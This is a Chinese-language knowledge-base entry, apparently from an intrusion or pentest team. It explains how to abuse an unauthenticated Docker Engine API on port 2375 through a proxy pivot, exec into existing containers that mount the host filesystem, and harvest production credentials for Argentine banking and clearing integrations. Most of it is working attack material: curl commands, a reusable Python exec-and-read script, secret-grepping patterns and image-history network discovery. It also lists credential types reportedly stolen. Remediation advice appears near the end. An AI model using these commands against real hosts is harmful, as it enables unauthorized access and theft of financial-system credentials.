# Docker Engine API 2375 未授权 → 既有宿主 bind 容器 exec 只读收割生产集成凭据

> 定位：本条目是 kb 521（新建特权容器→宿主 root）与 kb 629（已有 root→JKS/PFX 私钥）之间的第三形态。
> 不创建容器、不启停服务、不落 root shell，只借目标**已存在**的宿主 bind 容器做 exec 只读读取。

## 适用面
- dockerd 以 `-H tcp://0.0.0.0:2375`（或 daemon.json `"hosts":["tcp://0.0.0.0:2375"]`）监听，未启用 TLS 客户端认证。
- 宿主上跑着与银行/支付/清算/征信机构对接的容器化应用，生产配置以目录 bind 挂进容器
  （运维常见：`/etc/docker/prod/parametros:/etc/docker/parametros`）。
- 只要有一个容器把宿主根或配置目录 bind 进来，就等于拿到了宿主文件读权限。

## 0) 判活与版本
```bash
curl -sS -m 8 -x http://<PIVOT>:3128 http://<DOCKER>:2375/version
# 200 {"Platform":{"Name":"Docker Engine - Community"},"Version":"29.7.2","ApiVersion":"1.55",...}
```
- 关键判据：**不带任何 Authorization** 就能返回 Version/ApiVersion。
- 2376 + 客户端证书会表现为 TLS 握手/证书错误 → 不是本漏洞，放弃。
- 出现 `client version too new` → 路径前加 `/v1.55`。

## 1) 找「透视点」容器（先看 Binds，别急着建容器）
```bash
curl -sS -x http://<PIVOT>:3128 "http://<DOCKER>:2375/containers/json?all=1" \
 | python3 -c 'import sys,json
for c in json.load(sys.stdin):
    ms=[(m.get("Source"),m.get("Destination"),m.get("RW")) for m in (c.get("Mounts") or [])]
    if any(d in ("/","/host") or (s and "/etc/docker" in s) for s,d,rw in ms):
        print(c["Names"], "|", c["Image"], "|", c["State"], "|", ms)'
```
实测输出形态（18 个容器、105 个镜像）：
```
['/zzapk_rev2'] | <img> | running | [('/', '/host', False)]            # 宿主全盘只读
['/<prod-cryl>'] | <img> | running | [('/etc/docker/prod/parametros', '/etc/docker/parametros', ...)]
```
选择顺序：`State=running` 且 `RW=false` 且 Destination 为 `/` 或 `/host`。
`GET /containers/<name>/json` 可看完整 `HostConfig.Binds`。

## 2) 两步 exec（Tty:false 的输出必须解帧）
### 2.1 创建 exec
```bash
curl -sS -x http://<PIVOT>:3128 -X POST \
  "http://<DOCKER>:2375/containers/<PIVOT_CNAME>/exec" \
  -H 'Content-Type: application/json' -d '{
    "AttachStdout": true, "AttachStderr": true, "Tty": false,
    "Cmd": ["sh","-c","ls -la /host/etc/docker/prod/parametros; for f in /host/etc/docker/prod/parametros/*.yml; do echo \"== $f\"; cat \"$f\"; done"]
  }'
# 201 {"Id":"<EXEC_ID>"}
```
### 2.2 启动并取回显
```bash
curl -sS -x http://<PIVOT>:3128 -X POST \
  "http://<DOCKER>:2375/exec/<EXEC_ID>/start" \
  -H 'Content-Type: application/json' -d '{"Detach":false,"Tty":false}' -o resp.bin
python3 - <<'PY'
b=open('resp.bin','rb').read(); out=[]; i=0
while i+8<=len(b):
    n=int.from_bytes(b[i+4:i+8],'big'); out.append(b[i+8:i+8+n]); i+=8+n
print(b''.join(out).decode('utf-8','replace') if out else b.decode('utf-8','replace'))
PY
```
帧格式：`[1B 流类型 0/1/2][3B 0][4B 大端长度][payload]`。直接 cat 会看到乱码头。
`Tty:true` 返回裸文本，省去解帧，但跨版本行为不完全一致。

### 可复用脚本
```python
#!/usr/bin/env python3
# docker_api_exec_read.py —— 经未授权 Docker API 在既有容器里只读执行命令
import sys, requests

BASE  = "http://<DOCKER>:2375"
PROXY = {"http": "http://<PIVOT>:3128", "https": "http://<PIVOT>:3128"}  # 直连可省
S = requests.Session(); S.proxies = PROXY

def j(path, method="GET", body=None):
    r = S.request(method, BASE + path, json=body, timeout=30)
    print(f"[{method} {path}] {r.status_code}", file=sys.stderr)
    r.raise_for_status()
    return r.json() if r.content else {}

def demux(b):
    if not b: return ""
    out, i = [], 0
    while i + 8 <= len(b) and b[i] in (0, 1, 2):
        n = int.from_bytes(b[i+4:i+8], "big")
        out.append(b[i+8:i+8+n]); i += 8 + n
    return (b"".join(out) if out else b).decode("utf-8", "replace")

def read(container, path):
    cmd = f"ls -la {path}; echo ---; for f in {path}/*; do echo \"== $f\"; cat \"$f\"; done"
    e = j(f"/containers/{container}/exec", "POST",
          {"AttachStdout": True, "AttachStderr": True, "Tty": False,
           "Cmd": ["sh", "-c", cmd]})
    r = S.post(f"{BASE}/exec/{e['Id']}/start",
               json={"Detach": False, "Tty": False}, timeout=30)
    r.raise_for_status()
    return demux(r.content)

if __name__ == "__main__":
    for c in j("/containers/json?all=1"):
        ms = [(m.get("Source"), m.get("Destination"), m.get("RW"))
              for m in (c.get("Mounts") or [])]
        print(c["Names"][0], "|", c.get("Image"), "|", ms)
    print(read("<PIVOT_CNAME>", "/host/etc/docker/prod/parametros"))
```

## 3) 配置目录里优先抓什么
```bash
grep -Ei 'pass|pwd|secret|client|token|bearer|user|url|host' <CONFDIR>/*.yml
```
- **`${VAR:DEFAULT}` 里的 DEFAULT 就是实际生产值**（不是"未配置"）：大量系统直接靠该默认值运行，
  环境变量未覆盖也能用。看到 Base64 尾巴别放过。
- 行尾注释常自带明文：`auth_password: <B64>  # Desencriptado: <明文>`。
- 实测命中的字段族（值已脱敏）：
  | 字段 | 语义 |
  |---|---|
  | `echeq_url_base` / `echeq_clientId` / `echeq_clientSecret` | 电子支票 OAuth2 客户端身份 |
  | `link_user` / `link_password` | 上游接口账号口令 |
  | `auth_curl` / `auth_usuario` / `auth_password` | 央行 SFA token 端点 + 服务账号 |
  | `coelsa_bearer_auth`（整串 `Basic ...`）/ `coelsa_pfx_pass` / `coelsa_jks_pass` | 清算机构 Basic 头与证书商店口令 |
  | `usuario_worldsys` / `pass_worldsys` | 合规/征信平台账号 |
  | `coelsa_usuario_auth` / `coelsa_password_auth` | 上游登录账号 |
  | `usuario` / `password` / `as_ip` / `extension_dtaq` | AS/400 交换账号与目标主机 |
- 容器环境变量同样要查：`GET /containers/<name>/json` → `Config.Env`（如 `KC_DB_URL/KC_DB_USERNAME/KC_DB_PASSWORD`）。

## 4) 镜像 history = 免费的内网服务发现
```bash
curl -sS -x http://<PIVOT>:3128 http://<DOCKER>:2375/images/json \
 | python3 -c 'import sys,json;[print(i["Id"]) for i in json.load(sys.stdin)]' \
 | while read id; do
     curl -sS -x http://<PIVOT>:3128 "http://<DOCKER>:2375/images/$id/history" \
       | grep -oE 'echo [^"]*/etc/hosts[^"]*'
   done
```
命中形态：`echo "10.2.2.95 h.api.redlink.com.ar" >> /etc/hosts`
→ 直接得到「内部域名 ↔ 内网 IP」静态映射，后续不必扫段。

## 5) 只读纪律
- 只发 GET 与 exec 的 `cat/ls/grep`；**不** create/start/stop/rm/commit/pull。
- 不写文件、不改配置、不导出私钥（导出私钥属下一阶段，需单独授权）。
- 未对上游实发认证请求前，结论只能是「凭据完整、可冒充」，不能写「已成功冒充」。

## 6) 失败排查
| 现象 | 原因 / 处理 |
|---|---|
| connection refused / timeout | 2375 未监听或跳板不通；先在跳板 `nc -vz <DOCKER> 2375` |
| Squid 403 ERR_ACCESS_DENIED | 端口/方法不在白名单；改 `http://` 直转（不 CONNECT） |
| 400 `client version too new` | 路径加 `/v1.<ApiVersion>` |
| 404 `page not found` | 前缀重复或漏 `/containers/` |
| 400 `exec ID not found` | exec 绑错容器或已回收；每次重新 create exec |
| 回显乱码/二进制 | `Tty:false` 帧头未剥离（见 2.2） |
| exec 200 但空 body | distroless/scratch 无 `sh`；改 `["cat","<file>"]` 或换容器 |
| `cat: Permission denied` | 容器非 root；换 uid 0 容器 |
| Mounts 里没有 `/` 也没有配置目录 | 无透视点容器 → 走 kb 521 的 create 路线（同一未授权原语，但会产生新容器） |

## 7) 修复建议
1. 关闭 `0.0.0.0:2375`：改 unix socket，或 2376 + TLS 客户端证书；防火墙封禁 2375 全段。
2. 容器不要 bind 宿主 `/`；必要的配置目录单独挂载并设 `:ro` + 最小权限。
3. 生产集成凭据改由 Vault/KMS 注入，禁止以 `${VAR:明文}` 默认值或注释形式落在宿主目录。
4. 镜像构建时不要写死内网 hosts/DNS，避免 history 泄露内网拓扑。
5. 轮换本条目涉及的全部上游机构凭据与令牌，并核查上游访问日志。

## 8) 本次实测取得的凭据类别（值全部脱敏）
RedLink eCheq OAuth clientId/clientSecret + 接口账号口令；BCRA SFA 服务账号口令（含注释明文）；
Coelsa Basic 头 + PFX/JKS 口令 + 登录账号口令；WorldSys API 账号口令；Renaper 账号口令；
AS/400 交换账号口令（加密态）；Keycloak 生产库连接口令；另得 RedLink 内部 API 主机内网映射。